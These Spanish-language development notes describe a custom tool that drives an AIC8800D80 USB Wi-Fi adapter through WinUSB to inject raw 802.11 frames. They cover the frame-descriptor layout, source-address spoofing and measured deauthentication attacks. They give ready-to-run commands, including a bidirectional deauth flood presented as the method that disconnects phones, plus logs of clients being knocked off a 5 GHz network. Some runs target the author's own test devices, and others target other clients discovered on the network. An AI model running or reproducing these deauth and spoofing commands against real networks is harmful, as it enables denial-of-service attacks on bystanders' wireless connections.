# AIC8800D80 — TX crudo / deauth (WinUSB)

Estado: **deauth E2E confirmado al aire en 2,4 GHz y en 5 GHz, con víctima de prueba.**
En 5 GHz, un móvil de prueba (`42:81:41:55:4f:69`) **se desautenticó y re-asoció**
con un flood bidireccional de 10 s (`aic_kick_flood`): 3 Authentication +
4 Reassociation observados, 14,3 s sin datos.
En 2,4 GHz, la RT73 se desautenticó y re-asoció (ping 3/45 perdido).
El **spoofing de SA funciona**: un Authentication con SA falsa recibe respuestas
del AP dirigidas a esa MAC.

## Piezas

- `src/aic_fw.rs` — binario `aic_fw.exe`. Habla IPC (EP_OUT `0x02` / EP_IN `0x81`)
  y datos (EP_DATA_OUT `0x01`).
- `aic_safe_rebind_test.ps1` — rebind reversible vendor → WinUSB (RX monitor).
- Scripts de prueba TX: `C:\Users\INdaHouse\AppData\Local\Temp\opencode\aic_tx5_test2.ps1`
  y `aic_discover5.ps1` (logs en `C:\Users\Public\aic_tx5_test2.log` / `aic_discover5.log`).

## Formato TX (fullmac)

Linux `aicwf_usb_bus_txdata`:

```
USB header 4 B: u16 len (incluye los 4 B) | u8 type=0x01 data | u8 0
txdesc_api 28 B: hostdesc
802.11 frame + pad a 4 B
```

`hostdesc` (28 B):

| offset | campo | valor usado |
|---|---|---|
| 0 | packet_len | len del 802.11 frame |
| 2 | flags_ext | 0 |
| 4 | status_desc_addr | `0` / `1<<30 | rate` / `1<<31` (need_cfm) |
| 8 | eth_dest_addr | 0 (raw 802.11) |
| 14 | eth_src_addr | 0 |
| 20 | ethertype | 0 |
| 22 | ac | **3 (VO)** — `RWNX_HWQ_VO` |
| 23 | tid | 0xFF |
| 24 | vif_idx | inst_nbr de `MM_ADD_IF(monitor)` |
| 25 | staid | 0xFF |
| 26 | flags | `TXU_CNTRL_MGMT (1<<3)` (+ `1<<7` robust) |

`status_desc_addr`:

- `0` — como `rwnx_start_mgmt_xmit` (mgmt_tx): el firmware elige rate.
- `(1<<30) | rate_config` — como `rwnx_start_monitor_if_xmit` (inyección raw):
  `rate_config = format(11) | bw(7) | mcs(0)`.
  **5 GHz exige rate OFDM**: `4` = 6 Mbps, `8` = 24 Mbps. `0` = 1 Mbps CCK (solo 2.4 GHz).
- `(1<<31) | idx` — `need_cfm`: pide confirmación por `EP81`
  `USB_TYPE_CFG_DATA_CFM = 0x12`.

## Por qué antes no había TXDONE

Linux solo pone `need_cfm=1` para mgmt con primer byte `0xd0` (Action), `0x10`,
`0x30` o ethertype `0x8e88` (EAPOL). **Un deauth es `0xc0` → nunca pide CFM.**
El firmware no manda `0x12` si no se pide. Por eso el deauth inicial “no tenía
TXDONE”: no era un fallo del chip, era el comportamiento documentado.

Forzando `status_desc_addr = 1<<31`, el firmware sí confirma el deauth.

`status` (u32 LE, `union rwnx_hw_txstatus`): bit0 `tx_done`, bit1 `retry_required`,
bit2 `sw_retry_required`, bit3 `acknowledged`. **Ojo:** el bit3 no es fiable en
broadcast (el firmware lo pone a 1 sin ACK real), así que no se usa como prueba
de aire.

## Medido (2026-12-02, red `La Fory 3H`, 5180 MHz)

`aic_fw aic_probe d8:a7:56:31:bf:14 "La Fory 3H" 5180 3`:

```
AIC_PROBE_VARIANT auto (mgmt_tx):     probe_resp=6 to_us=6
AIC_PROBE_VARIANT fixed 6M OFDM:      probe_resp=7 to_us=7
AIC_PROBE_VARIANT fixed 24M OFDM:     probe_resp=7 to_us=7
AIC_PROBE_RESULT OK: el AP respondio a NUESTRA MAC en 5180 MHz
```

→ **TX al aire confirmado en 5 GHz** (el AP contestó a nuestro probe request).

`aic_fw aic_action ... 5180 3`: `TXDONE=3/3` (status=1).

`aic_fw aic_deauth ... 5180 cfm`:

- unicast al AP: `TXDONE=true status=1`
- broadcast: `TXDONE=true status=9` (bit3 no fiable)

→ **TXDONE del firmware para deauth a 5180 MHz**.

## Uso

```powershell
# con el AIC en WinUSB (AIC_NOHALT=1), red objetivo
aic_fw.exe aic_probe  d8:a7:56:31:bf:14 "La Fory 3H" 5180 3
aic_fw.exe aic_action d8:a7:56:31:bf:14 5180 3
aic_fw.exe aic_rsn    d8:a7:56:31:bf:14 5180 6          # RSN/PMF del AP
aic_fw.exe aic_deauth d8:a7:56:31:bf:14 1 broadcast 1 100 5180 cfm
aic_fw.exe aic_deauth d8:a7:56:31:bf:14 1 d8:a7:56:31:bf:14 1 100 5180 cfm

# prueba de spoofing de SA (determinista, auth 0xb0; el AP siempre responde)
aic_fw.exe aic_authspoof d8:a7:56:31:bf:14 5180 00:1d:43:10:0e:6a 00:11:22:33:44:55

# E2E deauth: descubre cliente, deauth con SA=BSSID y observa re-asociacion
# args: <BSSID> <freq> [scan] [count] [observe] [fixed|cfm] [forced_client] [vifmac|bssid] [reason]
aic_fw.exe aic_deauth_client d8:a7:56:31:bf:14 5180 8 10 25 fixed none bssid 1

# RECETA QUE FUNCIONA CON MOVILES: flood bidireccional (AP->cli, cli->AP, bcast)
# args: <BSSID> <freq> <client> [flood_secs] [reason] [tail_secs]
aic_fw.exe aic_kick_flood d8:a7:56:31:bf:14 5180 42:81:41:55:4f:69 10 1 10
# variante corta: N rondas de los 3 tipos de frame
# args: <BSSID> <freq> <client> [count] [reason] [observe_secs]
aic_fw.exe aic_kick d8:a7:56:31:bf:14 5180 42:81:41:55:4f:69 15 1 25
```

Restaurar siempre el driver vendor `aicusbwifi/oem410.inf` (los scripts lo hacen
en `finally`). **No** `FIRMWARE(8)`.

## E2E deauth a cliente — MEDIDO 2026-12-02

Modo `aic_deauth_client <BSSID> <freq> [scan_secs] [count] [observe_secs] [fixed|cfm] [forced_client] [vifmac|bssid] [reason]`:
descubre clientes del AP por el monitor, manda `count` deauths con **SA = BSSID
del AP** (spoof) y observa 802.11 durante `observe_secs`.

Primeras corridas (deauth puntual, 5 frames) contra `La Fory 3H` 5 GHz
(BSSID `d8:a7:56:31:bf:14`, 5180 MHz). **Resultado mixto: el deauth puntual no
basta con móviles.**

| corrida | cliente | modo | tx | frames_after | data_after | reassoc |
|---|---|---|---|---|---|---|
| 1 | 20:fe:00:77:a7:57 | cfm | 5/5 TXDONE=true | 41 | 8 | 0 |
| 2 | 98:54:1b:3d:46:b8 | fixed 6M | 5/5 | 3 | 0 | 0 |
| 3 | 20:fe:00:77:a7:57 | fixed 6M, obs 20 s | 5/5 | 101 | 28 | 0 |

- Corrida 3: el cliente **sigue con datos** tras 5 deauths → el deauth de-AP
  **no tuvo efecto** sobre `20:fe:00:77:a7:57`.
- Corrida 2 (`98:54:1b:3d:46:b8`): quedó a 3 tramas / 0 datos. Ambiguo: puede ser
  que se fuera a 2.4 GHz o que el deauth funcionara; sin re-asociación observada.

→ **Conclusión**: el deauth puntual de-AP es insuficiente con móviles. La receta
que funciona es el **flood bidireccional** (`aic_kick_flood`), ver más abajo.

### Por qué no es PMF (medido)

`aic_fw aic_rsn d8:a7:56:31:bf:14 5180` lee el RSN IE real del AP:

```
ie=0100000fac020200000fac04000fac020100000fac020c00
version=1  capab=0x000c  MFPC=0  MFPR=0  akm[0]=PSK
```

→ **802.11w/PMF desactivado** en el AP. Un deauth normal debería ser aceptado;
el cliente no lo ignora por PMF.

### Resuelto: el firmware SÍ transmite SA falsificada

La hipótesis anterior (que el firmware descarta SA spoofed) era **falsa**. La
confusión vino de usar `02:11:22:33:44:55` en un probe request: es una MAC
**localmente administrada** (bit 0x02) y muchos APs ignoran probe requests de
MACs locales. La prueba determinista con **Authentication (0xb0)** lo aclara:

`aic_fw aic_authspoof d8:a7:56:31:bf:14 5180 00:1d:43:10:0e:6a 00:11:22:33:44:55`
(vif = MAC propia, SA = MAC falsa globalmente administrada):

```
[tx] auth: TXDONE=true status=1
[rx] auth rsp a1=00:11:22:33:44:55 a2=d8:a7:56:31:bf:14   (x44)
AIC_AUTHSPOOF_RESULT auth_rsp=45 to_sa=44
AUTH-SPOOF CONFIRMADO
```

→ el AP respondió **a la MAC falsificada**: el frame salió al aire con SA
falsificada. **El spoofing de SA funciona**, incluso con el vif a nuestra MAC.
También funcionó con `vif MAC = BSSID` (auth del AP a sí mismo: `to_sa=7`).

Conclusión: el deauth con SA=BSSID **sí se transmite**; el problema anterior era
elegir clientes reales intermitentes (tráfico a ráfagas) como observables.

### Deauth E2E determinista en 2,4 GHz: CONFIRMADO

Víctima de prueba y controlada: la **RT73** (`00:0e:2e:4d:ee:4b`), conectada a
`d8:a7:56:31:bf:13` (2,4 GHz, canal 1 = 2412 MHz), con ping continuo a
`192.168.1.1` desde `192.168.1.147`.

`aic_fw aic_deauth_client d8:a7:56:31:bf:13 2412 6 10 20 fixed 00:0e:2e:4d:ee:4b bssid 1`:

```
[0..9] deauth -> 00:0e:2e:4d:ee:4b enviado fixed-rate (60B)
[rx] 00:0e:2e:4d:ee:4b assoc/reassoc (st=0) -> AP d8:a7:56:31:bf:13 len=78
AIC_DEAUTH_CLIENT_RESULT client=00:0e:2e:4d:ee:4b tx=10/10 frames_after=136 data_after=127 reassoc=1
DEAUTH E2E CONFIRMADO: 00:0e:2e:4d:ee:4b fue desautenticado y re-asocio en 2412 MHz
```

Y el ping desde la víctima:

```
Paquetes: enviados = 45, recibidos = 42, perdidos = 3   (6% perdidos)
Tiempo de espera agotado para esta solicitud.   (x3)
```

→ **Deauth real al aire confirmado**: la RT73 se desautenticó (3 pings perdidos)
y **re-asoció** al AP 16 ms después de los deauths. `reason=1`.

### Deauth E2E en 5 GHz: CONFIRMADO

`aic_fw aic_deauth_client d8:a7:56:31:bf:14 5180 8 10 25 fixed none bssid 1`
(2 corridas, cliente más activo):

```
corrida 1  client=42:81:41:55:4f:69  tx=10/10
  [rx] 42:81:41:55:4f:69 assoc/reassoc (st=2) -> AP d8:a7:56:31:bf:14 len=230
  reassoc=1  ->  DEAUTH E2E CONFIRMADO en 5180 MHz
corrida 2  client=98:54:1b:3d:46:b8  tx=10/10
  frames_after=0 data_after=0  ->  el cliente dejó de transmitir
```

La **Reassociation Request** (st=2) dirigida al BSSID 5 GHz, 22 ms después de los
deauths, es prueba directa de que el deauth salió al aire en 5 GHz. La corrida 2
(el cliente quedó mudo) es consistente con desconexión/cambio de banda.

### Deauth E2E en 5 GHz con víctima de prueba (móvil): CONFIRMADO

Víctima **de prueba y controlada**: el móvil del usuario, `42:81:41:55:4f:69`,
conectado a `La Fory 3H` 5 GHz.

Un deauth **directo** (`aic_deauth_client ... fixed <MAC> bssid 1`, 10 frames) **no**
lo desconectó: los móviles modernos ignoran el deauth directo. La receta que sí
funciona es un **flood bidireccional** (modo `aic_kick_flood`): AP→cliente,
cliente→AP y broadcast desde el AP, repetido durante N segundos, leyendo RX entre
ráfagas para observar la re-asociación.

`aic_fw aic_kick_flood d8:a7:56:31:bf:14 5180 42:81:41:55:4f:69 10 1 10`:

```
AIC_KICK_FLOOD bssid=d8:a7:56:31:bf:14 client=42:81:41:55:4f:69 freq=5180 flood=10s tail=10s reason=1
  [rx] 42:81:41:55:4f:69 auth (st=11) -> d8:a7:56:31:bf:14      (x3)
  [rx] 42:81:41:55:4f:69 assoc/reassoc (st=0) -> AP d8:a7:56:31:bf:14   (x4)
AIC_KICK_FLOOD fase1 sent=210 data=0 assoc=3 auth=2 probes=2
AIC_KICK_FLOOD_RESULT sent=210 data=16 assoc=4 auth=3 probes=2 max_gap_ms=14272
FLOOD CONFIRMADO: 42:81:41:55:4f:69 se desconecto y reconecto durante el ataque
```

→ el móvil **se desautenticó y re-asoció** (Authentication + Association repetidos),
quedó **14,3 s sin transmitir datos** durante el ataque y re-escaneó (probes).
**Deauth 5 GHz con víctima de prueba: PASS.**

Dos matices medidos:
- El deauth **puntual** (unos pocos frames) no basta con móviles: hace falta flood
  sostenido o el cliente re-asocia antes de que se note.
- `data=0` durante el flood **no** es prueba por sí solo (el móvil puede estar en
  reposo). La prueba es `assoc`/`auth` observados.

### Bit ACK del CFM: no fiable

`aic_acktest` existe, pero el bit `acknowledged` sale 0 en Action unicast al AP
que sí debería ACKear y 1 en broadcast sin ACK real (`status=9`). No se usa como
prueba de aire; la prueba buena es el roundtrip (probe/auth) y la re-asociación
observada.

## Pendiente

- **SM_CONNECT (cont.153-154, 2026-12-18, sm4-sm14):** `aic_deauth.ps1 -Mode smprobe`
  contra `La Fory 3H`. sm4-5: CFM ok pero sin IND. cont.154 (commit `3548be6`) añade
  en `bring_up_k`: `ME_CONFIG_REQ`/`ME_CHAN_CONFIG_REQ` + `MM_START` uapsd/lp_clk +
  `MM_SET_RF_CALIB` + `MM_SET_TXPWR_IDX_LVL v3` (CFM OK); smprobe single-session,
  RSN real de `SCANU_RESULT_IND`, MAC efuse consultada (= `00:1d:43:10:0e:69`).
  Resultado sm6-sm14: `SM_CONNECT_CFM status=0` pero `SM_CONNECT_IND status=1`
  (~700 ms, sin assoc req/rsp IEs, `ap_idx=0 aid=0 eapol_ap=0 identity=false`).
  `SM_CONNECT_REQ` verificado **byte-idéntico** al vendor pcap exitoso
  (`C:\Users\Public\aic_boot.pcap`). Descartado: REQ/RSN/PMF/banda/canal/BSS
  cache/doble reset/MAC/calib+txpwr defaults. **Sigue abierto**: MLME aborta
  auth/assoc sin mgmt frames; siguiente = USBPcap de conexión vendor exitosa
  completa o calib RF real del chip.
- Integración en la app: **hecha** (E0-32) - comando Tauri `aic_deauth`
  (`usb_raw.rs`) + panel UI, con rebind reversible `aic_deauth.ps1` y
  restauración del vendor `aicusbwifi/oem410.inf` en `finally`.
- `MM_STA_ADD_REQ` / `MM_SET_VIF_STATE_REQ` no usados; el firmware acepta el TX
  con `staid=0xFF` y vif monitor. Solo harían falta para asociar como STA.

## Notas de uso / seguridad

- Los scripts son reversibles: rebind WinUSB → prueba → restaurar `aicusbwifi/oem410.inf` en `finally`.
- No `FIRMWARE(8)`, no `aicloadfw`.
- Logs: `C:\Users\Public\aic_*.log`.
- `AIC_NOHALT=1` obligatorio para no hacer `clear_halt`.
